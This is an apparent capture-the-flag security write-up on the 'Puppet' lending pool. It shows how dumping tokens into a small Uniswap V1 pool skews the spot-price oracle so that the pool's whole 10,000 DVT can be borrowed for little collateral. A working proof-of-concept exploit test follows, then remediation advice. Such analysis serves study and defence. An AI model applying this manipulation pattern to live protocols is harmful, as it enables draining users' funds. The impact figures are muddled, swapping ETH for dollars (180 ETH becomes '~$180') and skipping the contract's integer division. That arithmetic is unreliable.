# PuppetPool Security Analysis Report

## Executive Summary

**Critical Vulnerability**: Oracle Price Manipulation via Uniswap Reserves
**Risk Level**: Critical
**Impact**: Complete drain of lending pool funds (10,000 DVT tokens)
**Attack Vector**: Direct market manipulation of Uniswap V1 exchange reserves

## Contract Overview

The PuppetPool is a lending protocol that uses a Uniswap V1 exchange as a price oracle to determine collateral requirements for borrowing DVT tokens.

### Key Components:
- **Oracle**: Uniswap V1 exchange address used for price discovery
- **Collateral**: ETH deposits required as 2x the token value
- **Price Calculation**: `computeOraclePrice() = ETH_reserve / DVT_reserve`

## Sequential Vulnerability Analysis

### 1. Oracle Implementation Analysis

```solidity
address public uniswapOracle;  // Line 13 - Just a public address
```

**Finding**: The `uniswapOracle` is simply a public address pointing to a Uniswap V1 exchange contract. There's no validation or protection against manipulation.

### 2. Price Calculation Deep Dive

```solidity
function computeOraclePrice() public view returns (uint256) {
    return uniswapOracle.balance.div(token.balanceOf(uniswapOracle));  // Line 43
}
```

**Critical Analysis**:
- **Formula**: `Price = ETH_balance / DVT_balance`
- **No Safeguards**: No TWAP (Time-Weighted Average Price), no minimum liquidity checks
- **Direct Dependency**: Price reflects current exchange state immediately
- **Manipulation Potential**: Any large trade immediately affects the price

### 3. Borrow Function Vulnerability

```solidity
function borrow(uint256 borrowAmount) public payable nonReentrant {
    uint256 tokenPriceInWei = computeOraclePrice();           // Line 26
    uint256 depositRequired = borrowAmount.mul(tokenPriceInWei) * 2;  // Line 27
    // ... rest of function
}
```

**Vulnerability Chain**:
1. Function calls `computeOraclePrice()` at execution time
2. Price is calculated based on current Uniswap reserves
3. If reserves are manipulated, collateral requirement is artificially reduced
4. Attacker can borrow tokens with minimal collateral

## The Attack Vector

### Initial State (from test setup):
- Uniswap Exchange: 10 ETH, 10 DVT (1:1 ratio)
- Oracle Price: `10 ETH / 10 DVT = 1 ETH per DVT`
- Pool Balance: 10,000 DVT available for lending
- Attacker Balance: 100 DVT tokens

### Attack Execution Flow:

#### Step 1: Market Manipulation
```javascript
// Attacker swaps DVT tokens for ETH on Uniswap
// This floods the exchange with DVT and drains ETH
await uniswapExchange.tokenToEthSwapInput(
    ATTACKER_TOKEN_BALANCE,  // 100 DVT
    1,                       // min ETH out
    deadline
);
```

**Impact on Reserves**:
- Before: 10 ETH, 10 DVT
- After: ~1 ETH, ~110 DVT (approximately, due to trading fees)
- New Price: `1 ETH / 110 DVT ≈ 0.009 ETH per DVT`

#### Step 2: Exploit Cheap Borrowing
```javascript
// Now tokens are artificially cheap due to manipulation
const newPrice = await lendingPool.computeOraclePrice();
// newPrice is now ~0.009 ETH instead of 1 ETH

// Borrow all tokens with minimal collateral
await lendingPool.borrow(
    POOL_INITIAL_TOKEN_BALANCE,  // 10,000 DVT
    { value: calculateMinimumCollateral() }
);
```

**Collateral Calculation**:
- Required: `10,000 DVT × 0.009 ETH × 2 = 180 ETH`
- But attacker gained ~9 ETH from Step 1 swap
- Net cost: ~171 ETH for 10,000 DVT worth 10,000 ETH at fair price

#### Step 3: Arbitrage Recovery
```javascript
// Attacker can restore market price and profit from arbitrage
// Or keep tokens worth much more than collateral paid
```

## Root Cause Analysis

### Primary Vulnerabilities:

1. **Oracle Manipulation**:
   - Single-block price dependency
   - No TWAP or price smoothing
   - Direct exposure to market manipulation

2. **Liquidity Risk**:
   - Small liquidity pool (10 ETH/DVT) easily manipulated
   - No minimum liquidity requirements

3. **Flash Loan Attack Vector**:
   - Single transaction can manipulate price and exploit
   - No time delays or multi-block verification

4. **Economic Incentive Misalignment**:
   - Cost of manipulation < profit from exploitation
   - 2x collateral insufficient when price is artificially reduced

### Why Standard Protections Fail:

1. **ReentrancyGuard**: Protects against reentrancy but not price manipulation
2. **Collateral Requirements**: 2x multiplier meaningless when price is manipulated
3. **No Token Balance Issue**: Having zero tokens doesn't break the contract - the real issue is price manipulation

## Proof of Concept

```javascript
it('Exploit', async function () {
    // Step 1: Manipulate Uniswap price by dumping tokens
    await this.token.approve(this.uniswapExchange.address, ATTACKER_INITIAL_TOKEN_BALANCE, { from: attacker });

    const deadline = (await web3.eth.getBlock('latest')).timestamp * 2;
    await this.uniswapExchange.tokenToEthSwapInput(
        ATTACKER_INITIAL_TOKEN_BALANCE,  // 100 DVT
        1,                               // minimum ETH
        deadline,
        { from: attacker }
    );

    // Step 2: Verify price manipulation
    const manipulatedPrice = await this.lendingPool.computeOraclePrice();
    console.log('Manipulated price:', manipulatedPrice.toString());

    // Step 3: Calculate required collateral for borrowing all tokens
    const collateralRequired = POOL_INITIAL_TOKEN_BALANCE.mul(manipulatedPrice).mul(new BN('2'));

    // Step 4: Borrow all tokens with minimal collateral
    await this.lendingPool.borrow(POOL_INITIAL_TOKEN_BALANCE, {
        from: attacker,
        value: collateralRequired
    });
});
```

## Impact Assessment

### Financial Impact:
- **Direct Loss**: 10,000 DVT tokens ($10,000 at fair price)
- **Collateral Paid**: ~180 ETH (~$180 at manipulated price)
- **Net Profit**: ~$9,820 profit for attacker

### Systemic Risk:
- Complete loss of pool liquidity
- Oracle manipulation affects price discovery
- Undermines trust in the lending protocol

## Remediation Recommendations

### Immediate Fixes:

1. **Implement TWAP Oracle**:
   ```solidity
   // Use time-weighted average price over multiple blocks
   function computeOraclePrice() public view returns (uint256) {
       return getTWAPPrice(uniswapOracle, TWAP_PERIOD);
   }
   ```

2. **Add Minimum Liquidity Checks**:
   ```solidity
   require(uniswapOracle.balance >= MIN_ETH_LIQUIDITY, "Insufficient liquidity");
   require(token.balanceOf(uniswapOracle) >= MIN_TOKEN_LIQUIDITY, "Insufficient liquidity");
   ```

3. **Implement Price Change Limits**:
   ```solidity
   uint256 priceChange = currentPrice.sub(lastPrice).mul(100).div(lastPrice);
   require(priceChange <= MAX_PRICE_CHANGE, "Price change too large");
   ```

### Long-term Solutions:

1. **Multiple Oracle Sources**: Use Chainlink or other decentralized oracles
2. **Circuit Breakers**: Pause borrowing when large price movements detected
3. **Higher Collateralization**: Increase collateral requirements for large borrows
4. **Time Delays**: Add waiting periods for large borrows
5. **Borrowing Limits**: Implement per-user and per-block borrowing limits

## Conclusion

The PuppetPool contract contains a critical oracle manipulation vulnerability that allows attackers to drain the entire lending pool with minimal capital. The root cause is the naive reliance on spot price from a low-liquidity Uniswap exchange without any manipulation protections. This vulnerability demonstrates why DeFi protocols must implement robust oracle security measures and consider economic attack vectors during design.

**Severity**: Critical
**Exploitability**: High
**Business Impact**: Total loss of funds
**Recommended Action**: Immediate protocol pause and oracle redesign